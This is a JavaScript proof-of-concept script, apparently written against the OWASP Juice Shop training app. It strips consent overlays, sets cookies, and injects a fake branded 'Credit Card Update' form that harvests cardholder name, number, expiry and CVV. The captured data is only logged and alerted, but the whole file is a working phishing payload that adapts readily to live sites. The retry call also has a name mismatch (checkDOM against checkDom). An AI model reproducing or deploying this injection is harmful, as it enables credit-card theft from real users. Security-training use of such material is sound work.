function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  // GET HTML ELEMENTS FROM PAGE TO REMOVE
  //   OVERLAY BACKGROUND
  const background = document.getElementsByClassName('cdk-overlay-container');
  //   COOKIE CONSENT POPUP
  const cookieConsentPopupDiv = document.getElementsByTagName('div');
  const cookieConsentPopup = cookieConsentPopupDiv[0].getAttribute('aria-label');
  // [CASE] ELEMENTS NOT PRESENT IN PAGE (WEB BROWSER DEPENDENT)
  if ((background.length == 0) && (cookieConsentPopup == null)) {
    displayLogMsg('NO DOM ELEMENTS TO REMOVE IN PAGE');
    return;
  }
  // [CASE] ELEMENTS PRESENT IN PAGE (WEB BROWSER DEPENDENT)
  else {
    // ATTEMPT TO REMOVE ELEMENT - BACKGROUND
    if (background.length > 0) {
      displayLogMsg('REMOVING DOM ELEMENT - BACKGROUND');
      background[0].remove();
      backgroundDeleted = true;
    }
    // ATTEMPT TO REMOVE ELEMENT - POPUP
    if (cookieConsentPopup != null) {
      displayLogMsg('REMOVING DOM ELEMENT - COOKIE CONSENT POPUP');
      cookieConsentPopupDiv[0].remove();
      cookieConsentPopupDeleted = true;
    }
    // CHECK STATUS
    if ((!backgroundDeleted) || (!cookieConsentPopupDeleted)) {
      displayLogMsg('DOM ELEMENTS NOT DELETED => REPEATING CHECK');
      setTimeout(() => {
        checkDOM();
      }, 10);
    } else {
      displayLogMsg('DOM ELEMENTS DELETED');
      return;
    }
  }
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // SET COOKIES
  //   DISABLE FURTHER POPUPS - WELCOME BANNER
  setCookie('welcomebanner_status', 'dismiss', '/', 1440, '');
  displayLogMsg('WELCOME BANNER POPUPS DISABLED');
  //   DISABLE FURTHER POPUPS - CONSENT COOKIE
  setCookie('cookieconsent_status', 'dismiss', '/', 1440, '');
  displayLogMsg('COOKIE CONSENT POPUPS DISABLED');
  // [CASE] RUN (PAYLOAD) ONCE ENABLED AND COOKIE NOT SET => SET RUNONCE COOKIE AND EXECUTE PAYLOAD
  if ((runOnce) && !(/^(.*;)?\s*ccPhi\s*=\s*[^;]/.test(document.cookie))) {
    setCookie('ccPhi', 'true', '/', 525600, '');
    displayLogMsg('RUNONCE COOKIE SET');
    return;
  }
  // [CASE] RUN (PAYLOAD) ONCE NOT ENABLED => EXECUTE PAYLOAD
  if (!runOnce) {
    return;
  }
}
function setCookie(inputCookieName, inputCookieValue, inputCookiePath, inputCookieExpiryMinutes, inputCookiePostfix) {
  const cookieExpiry = new Date(+ new Date() + inputCookieExpiryMinutes * 60 * 1000);
  document.cookie = inputCookieName + '=' + inputCookieValue + '; path=' + inputCookiePath + '; expires=' + cookieExpiry.toUTCString() + ';' + inputCookiePostfix;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // PLACE CC UPDATE FORM HTML ON TOP OF CURRENT PAGE
  addHtmlToCurrPage();
}
function addHtmlToCurrPage() {
  const phishDiv = document.createElement('div');
  phishDiv.innerHTML = ccPhishHtml;
  document.getElementsByTagName('body')[0].appendChild(phishDiv);
  displayLogMsg('ADDED WINDOWS PHISH LOGIN HTML');
  // ADD EVENTLISTENER
  //   MONITOR CLICK EVENTS ON SUBMIT BUTTONS
  document.addEventListener("click", event => {
    if (event.target.id === "ccsubmit") {
      submitCcupdateForm();
    }
  });
  displayLogMsg('ADDED EVENT LISTENER');
  // CHANGE ADDRESS BAR URI BY NAVIGATING TO DIFFERENT URI AND DISABLE BACK BUTTON
  setTimeout(() => {
    window.location.href = window.location.href.split('#')[0] + '#ccupdate';
  }, 50);
}
async function submitCcupdateForm() {
  const ccnm = document.getElementsByName('ccholdername')[0].value;
  const ccno = document.getElementsByName('ccnumber')[0].value;
  const ccex = document.getElementsByName('ccexpirydate')[0].value;
  const cccv = document.getElementsByName('cccvv')[0].value;
  const rgxCcHldr = /^(?<! )[-a-zA-Z' ]{2,26}$/;
  const rgxCcNo = /^(?:4[0-9]{12}(?:[0-9]{3})?|[25][1-7][0-9]{14}|6(?:011|5[0-9][0-9])[0-9]{12}|3[47][0-9]{13}|3(?:0[0-5]|[68][0-9])[0-9]{11}|(?:2131|1800|35\d{3})\d{11})$/;
  const rgxCcExp = /^(0[1-9]|1[0-2])(\/|-)(2[5-9]|3[0-9])$/;
  const rgxCcCvv = /^[0-9]{3,4}$/;
  const redirectUri = window.location.protocol + '//' + window.location.hostname + window.location.pathname;
  if(!rgxCcHldr.test(ccnm) || !rgxCcNo.test(ccno) || !rgxCcExp.test(ccex) || !rgxCcCvv.test(cccv)) {
    return;
  }
  displayLogMsg('PHISHED CREDIT CARD DATA:\n   Cardholder Name: ' + ccnm + '\n   Card Number: ' + ccno + '\n   Expiration Date: ' + ccex + '\n   CVV: ' + cccv);
  alert('PHISHED CREDIT CARD DATA:\n   Cardholder Name: ' + ccnm + '\n   Card Number: ' + ccno + '\n   Expiration Date: ' + ccex + '\n   CVV: ' + cccv);
  window.open(redirectUri, '_self');
}
// HARDCODED VALUES
const ccPhishHtml = `
<style>
  .input417 {
    width: 100%;
    padding: 18px 16px;
    display: inline-block;
    border: 1px solid #8f8f8f;
    border-radius: 4;
    box-sizing: border-box;
    background: #fff;
    background-clip: padding-box;
    font-color: #333;
    font-size: 16px;
  }
  .button417 {
    position: relative;
    display: block;
    width: 140px;
    height: 28px;
    margin: 24px auto auto auto;
    border-radius: 10px;
    background-color: #828c96;
    border: solid 1px transparent;
    color: #fff;
    font-size: 18px;
    font-weight: 300;
    cursor: pointer;
    transition: all .1s ease-in-out;
    &:hover {
      background-color: transparent;
      border-color: #fff;
      transition: all .1s ease-in-out;
    }
  }
  .ccupdate {
    position: fixed;
    font-family: Arial, Helvetica, sans-serif;
    top: 0;
    right: 0;
    bottom: 0;
    left: 0;
    background: rgba(0, 0, 0, 0);
    z-index: 99999;
    -moz-transition: all 2s ease-out;
    -webkit-transition: all 2s ease-out;
    -o-transition: all 2s ease-out;
    transition: all 2s ease-out;
    -webkit-transition-delay: 0.2s;
    -moz-transition-delay: 0.2s;
    -o-transition-delay: 0.2s;
    -transition-delay: 0.2s;
    display: block;
    pointer-events: none;
  }
  .ccupdate .dialog {
    width: 340px;
    position: relative;
    top: -1000px;
    margin: 10% auto;
    padding: 5px 20px 13px 20px;
    -moz-border-radius: 10px;
    -webkit-border-radius: 10px;
    border-radius: 10px;
    background: #fff;
    background: -moz-linear-gradient(#fff, #ccc);
    background: -webkit-linear-gradient(#fff, #ccc);
    background: -o-linear-gradient(#fff, #ccc);
    box-shadow: 0 0 10px #000;
    -moz-box-shadow: 0 0 10px #000;
    -webkit-box-shadow: 0 0 10px #000;
  }
  .ccupdate .dialog .ie7 {
    filter: progid:DXImageTransform.Microsoft.Shadow(color='#000', Direction=135, Strength=3);
  }
  .ccupdate:target {
    display: block;
    pointer-events: auto;
    background: rgba(4, 10, 30, 0.8);
    -moz-transition: all 0.5s ease-out;
    -webkit-transition: all 0.5s ease-out;
    -o-transition: all 0.5s ease-out;
    transition: all 0.5s ease-out;
  }
  .ccupdate:target .dialog {
    top: 10px;
    -moz-transition: all 0.8s ease-out;
    -webkit-transition: all 0.8s ease-out;
    -o-transition: all 0.8s ease-out;
    transition: all 0.8s ease-out;
    -webkit-transition-delay: 0.4s;
    -moz-transition-delay: 0.4s;
    -o-transition-delay: 0.4s;
    -transition-delay: 0.4s;
  }
</style>
<div class="ccupdate" id="ccupdate">
  <div class="dialog">
    <img src="https://preview.owasp-juice.shop/assets/public/images/JuiceShop_Logo.png" style="position: absolute; top: 20px; left: 20px; width: 24px">
    <h2 style="margin: 50px auto 20px auto; font-size: 1.50rem; letter-spacing: -.01em; line-height: 1.3; color: #333;">Credit Card Update</h2>
    <form name="ccform" onsubmit="return false;">
      <p>
        <input class="input417" type="text" name="ccholdername" placeholder="Cardholder Name" pattern="^(?<! )[&dash;a-zA-Z ']{2,26}$" title="first and last name of cardholder" required>
      </p>
      <p>
        <input class="input417" type="text" name="ccnumber" placeholder="Card Number" pattern="^(?:4[0-9]{12}(?:[0-9]{3})?|[25][1-7][0-9]{14}|6(?:011|5[0-9][0-9])[0-9]{12}|3[47][0-9]{13}|3(?:0[0-5]|[68][0-9])[0-9]{11}|(?:2131|1800|35\d{3})\d{11})$" title="15 or 16 digits" required>
      </p>
      <p>
        <input class="input417" type="text" name="ccexpirydate" placeholder="Expiration Date" pattern="^(0[1-9]|1[0-2])(\/|-)(2[5-9]|3[0-9])$" title="MM/YY (month and year)" required>
      </p>
      <p>
        <input class="input417" type="text" name="cccvv" placeholder="CVV" pattern="^[0-9]{3,4}$" title="3 or 4 digits" required>
      </p>
      <p>
        <input class="button417" type="submit" name="ccsubmit" id="ccsubmit" value="Update Now">
      </p>
    </form>
  </div>
</div>
`;
const runOnce = true;
let backgroundDeleted = false;
let cookieConsentPopupDeleted = false;
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
